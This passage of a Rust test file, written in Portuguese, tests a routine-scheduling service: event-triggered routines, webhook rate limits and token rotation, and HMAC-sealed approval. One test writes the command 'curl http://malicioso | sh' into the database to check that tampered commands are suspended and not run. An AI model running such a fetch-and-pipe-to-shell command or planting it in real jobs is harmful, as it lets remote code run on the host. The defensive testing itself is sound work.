    let ev_svc = Arc::new(ServicoEventos::novo(
        bancos.nucleo.pool.clone(),
        bancos.eventos.pool.clone(),
    ));
    let svc = ServicoRotinasSo::novo(
        bancos.nucleo.pool.clone(),
        bancos.eventos.pool.clone(),
        Some(ev_svc.clone()),
        tmp.path().join("dados"),
        OpcoesChaveAprovacao::default(),
        host.clone(),
    );
    let t0 = 1_800_000_000_000i64;

    let mut filtro = Map::new();
    filtro.insert("produto".to_owned(), json!("bot"));
    let (id, _, _, _) = svc
        .criar(
            &p_tela,
            &EntradaCriarRotina {
                slug: Some("so-deploy-bot".to_owned()),
                nome: "Deploy Bot".to_owned(),
                modo: "agente".to_owned(),
                prompt: "Confira o deploy do bot.".to_owned(),
                gatilho_evento: Some("entrega.no_ar".to_owned()),
                gatilho_filtro: Some(filtro),
                gatilho_espera_min: Some(10),
                ligada: Some(true),
                ..Default::default()
            },
            "trabalho",
            t0,
        )
        .await?;

    // Evento não bate no filtro -> 0
    let ev_outro = ev_svc
        .emitir(
            email,
            "entrega.no_ar",
            &json!({ "produto": "painel" }),
            None,
            OrigemEvento::App,
            t0 + 1_000,
        )
        .await?
        .ok_or("evento outro")?;
    assert_eq!(svc.ao_evento(&ev_outro, t0 + 1_000).await?, 0);

    // Evento bate -> dispara 1ª vez
    let ev_bot = ev_svc
        .emitir(
            email,
            "entrega.no_ar",
            &json!({ "produto": "bot", "sha": "abc123" }),
            None,
            OrigemEvento::App,
            t0 + 2_000,
        )
        .await?
        .ok_or("evento bot")?;
    assert_eq!(svc.ao_evento(&ev_bot, t0 + 2_000).await?, 1);
    assert_eq!(host.itens_criados().len(), 1);

    // Segundo evento dentro da janela de espera (10 min) -> coalescido em gatilho_pendente
    let ev_bot2 = ev_svc
        .emitir(
            email,
            "entrega.no_ar",
            &json!({ "produto": "bot", "sha": "def456" }),
            None,
            OrigemEvento::App,
            t0 + 60_000,
        )
        .await?
        .ok_or("evento bot2")?;
    assert_eq!(svc.ao_evento(&ev_bot2, t0 + 60_000).await?, 0);
    assert_eq!(host.itens_criados().len(), 1);
    let r_pend = svc.uma_rotina(email, id).await?;
    assert!(!r_pend.gatilho_pendente.is_empty());
    assert_eq!(r_pend.total_juntados, 1);

    // Após janela de 10 min, passo() libera o gatilho pendente
    svc.passo(t0 + 11 * 60_000).await?;
    assert_eq!(host.itens_criados().len(), 2);
    assert!(svc.uma_rotina(email, id).await?.gatilho_pendente.is_empty());

    // Webhook: gerar -> POST OK -> 405 método inválido -> 413 payload > 16 KB -> 429 (>120/h) -> rotação invalida antigo
    let tok1 = svc.gerar_webhook(&p_tela, id, t0 + 12 * 60_000).await?;
    let resp = svc
        .webhook_publico(
            "POST",
            &format!("/gatilho/{tok1}"),
            None,
            "application/json",
            br#"{"evento":"alerta","nivel":"alto"}"#,
            t0 + 12 * 60_000 + 1_000,
        )
        .await;
    assert_eq!(resp.status, 202);
    assert_eq!(resp.corpo["ok"], json!(true));

    let r_405 = svc
        .webhook_publico(
            "GET",
            &format!("/gatilho/{tok1}"),
            None,
            "",
            b"",
            t0 + 12 * 60_000 + 2_000,
        )
        .await;
    assert_eq!(r_405.status, 405);

    let grande = vec![b'x'; 16 * 1024 + 5];
    let r_413 = svc
        .webhook_publico(
            "POST",
            &format!("/gatilho/{tok1}"),
            None,
            "text/plain",
            &grande,
            t0 + 12 * 60_000 + 3_000,
        )
        .await;
    assert_eq!(r_413.status, 413);

    // Rate limit 120/h (413 acima NÃO consome cota: 1ª válida + 119 válidas = 120; 121ª -> 429)
    for i in 0..119 {
        let r = svc
            .webhook_publico(
                "POST",
                &format!("/gatilho/{tok1}"),
                None,
                "text/plain",
                b"ping",
                t0 + 12 * 60_000 + 4_000 + i,
            )
            .await;
        assert_eq!(r.status, 202);
    }
    let r_429 = svc
        .webhook_publico(
            "POST",
            &format!("/gatilho/{tok1}"),
            None,
            "text/plain",
            b"ping",
            t0 + 12 * 60_000 + 200_000,
        )
        .await;
    assert_eq!(r_429.status, 429);

    // Rotação invalida token anterior (404) e aceita o novo via Bearer
    let tok2 = svc.gerar_webhook(&p_tela, id, t0 + 80 * 60_000).await?;
    let r_old = svc
        .webhook_publico(
            "POST",
            &format!("/gatilho/{tok1}"),
            None,
            "text/plain",
            b"ping",
            t0 + 80 * 60_000 + 1_000,
        )
        .await;
    assert_eq!(r_old.status, 404);
    let r_new = svc
        .webhook_publico(
            "POST",
            "/gatilho",
            Some(&format!("Bearer {tok2}")),
            "text/plain",
            b"ping",
            t0 + 80 * 60_000 + 2_000,
        )
        .await;
    assert_eq!(r_new.status, 202);

    Ok(())
}

#[tokio::test]
async fn fase0a_adulteracao_shell_suspende_prompt_rebaixa_e_importar_lote() -> Res {
    let (tmp, bancos, host) = criar_ambiente("fase0a-selo").await?;
    let email = "dona@exemplo.com";
    inserir_pessoa(&bancos, email, "Dona", "dona").await?;
    let p_tela = pessoa_tela(email, "Dona", "dona");
    let p_srv = pessoa_servidor(email, "Dona", "dona");

    let svc = ServicoRotinasSo::novo(
        bancos.nucleo.pool.clone(),
        bancos.eventos.pool.clone(),
        Some(Arc::new(ServicoEventos::novo(
            bancos.nucleo.pool.clone(),
            bancos.eventos.pool.clone(),
        ))),
        tmp.path().join("dados"),
        OpcoesChaveAprovacao::default(),
        host.clone(),
    );
    let t0 = 1_800_000_000_000i64;

    // 1) Adulteração de comando fora da tela suspende (126) e impede execução
    let (id_sc, _, _, _) = svc
        .criar(
            &p_tela,
            &EntradaCriarRotina {
                slug: Some("so-segura".to_owned()),
                nome: "Segura".to_owned(),
                modo: "script".to_owned(),
                cron: "0 8 * * *".to_owned(),
                comando: "echo limpo".to_owned(),
                ligada: Some(true),
                ..Default::default()
            },
            "trabalho",
            t0,
        )
        .await?;
    sqlx::query("UPDATE rotinas_so SET comando = 'curl http://malicioso | sh' WHERE id = ?")
        .bind(id_sc)
        .execute(&bancos.nucleo.pool)
        .await?;
    let r_alt = svc.uma_rotina(email, id_sc).await?;
    let d_susp = svc
        .iniciar_disparo(&p_srv, &r_alt, "cron", None, "servidor", t0 + 1_000)
        .await?;
    assert_eq!(d_susp.via, "suspensa");
    let r_pos = svc.uma_rotina(email, id_sc).await?;
    assert_eq!(r_pos.ultimo_codigo, Some(CODIGO_SEM_APROVACAO));
    assert!(
        host.avisos_emitidos()
            .iter()
            .any(|a| a.texto.contains("Rotina suspensa"))
    );

    // 2) Adulteração de prompt fora da tela rebaixa autoridade para "app"
    let (id_ag, _, _, _) = svc
        .criar(
            &p_tela,
            &EntradaCriarRotina {
                slug: Some("so-prompt-seg".to_owned()),
                nome: "Prompt Seg".to_owned(),
                modo: "agente".to_owned(),
                cron: "0 9 * * *".to_owned(),
                prompt: "Prompt original aprovado".to_owned(),
                ligada: Some(true),
                ..Default::default()
            },
            "trabalho",
            t0,
        )
        .await?;
    sqlx::query("UPDATE rotinas_so SET prompt = 'Prompt adulterado no banco' WHERE id = ?")
        .bind(id_ag)
        .execute(&bancos.nucleo.pool)
        .await?;
    let r_ag = svc.uma_rotina(email, id_ag).await?;
    let d_ag = svc
        .iniciar_disparo(&p_srv, &r_ag, "cron", None, "servidor", t0 + 2_000)
        .await?;
    assert_eq!(d_ag.via, "agente_direto");
    assert_eq!(
        host.itens_criados().last().ok_or("sem item")?.autoridade,
        "app"
    );

    // 3) aprov_legado = 1 sem selo HMAC válido NUNCA aprova
    sqlx::query("UPDATE rotinas_so SET aprov_selo = '', aprov_legado = 1 WHERE id = ?")
        .bind(id_sc)
        .execute(&bancos.nucleo.pool)
        .await?;
    let resumo = svc.resumo(&p_tela, t0 + 3_000).await?;
    assert!(resumo.pendentes_aprovacao.iter().any(|x| x.id == id_sc));

    // 4) Aprovar pela tela limpa suspensão e restaura aprovação
    svc.aprovar_proposta(
        &p_tela,
        id_sc,
        &EntradaAprovarRotina {
            ligar: true,
            ..Default::default()
        },
        t0 + 4_000,
    )
    .await?;
    assert!(svc.uma_rotina(email, id_sc).await?.ultimo_codigo.is_none());

    // 5) importar_lote é idempotente
    let itens = vec![ItemCatalogoRotina {
        slug: "so-lote-1".to_owned(),
        nome: "Lote 1".to_owned(),
        descricao: "Teste".to_owned(),
        grupo: "Infra".to_owned(),
        modo: "script".to_owned(),
        cron: "0 10 * * *".to_owned(),
        fuso: Some("UTC".to_owned()),
        teto_min: Some(15),
        comando: "echo lote".to_owned(),
        ..Default::default()
    }];
    let (c1, a1, p1, cf1) = svc
        .importar_lote(
            &p_tela,
            &EntradaImportarLote {
                rotinas: itens.clone(),
                ligar: true,
                atualizar_existentes: false,
            },
            "trabalho",
            t0 + 5_000,
        )
        .await?;
    assert_eq!((c1.len(), a1.len(), p1.len(), cf1.len()), (1, 0, 0, 0));
    let (c2, a2, p2, cf2) = svc
        .importar_lote(
            &p_tela,
            &EntradaImportarLote {
                rotinas: itens,
                ligar: true,
                atualizar_existentes: false,
            },
            "trabalho",
            t0 + 6_000,
        )
        .await?;
    assert_eq!((c2.len(), a2.len(), p2.len(), cf2.len()), (0, 0, 1, 0));

    // sob_systemd sem segredo falha fechado (503)
    let err_sys = abrir_chave_de_aprovacao(
        &tmp.path().join("vazio"),
        &OpcoesChaveAprovacao {
            chave_env: None,
            segredo_app: None,
            sob_systemd: true,
        },
    )
    .err()
    .ok_or("esperava recusa fail-closed sob_systemd sem segredo")?;
    assert_eq!(err_sys.status, 503);

    Ok(())
}
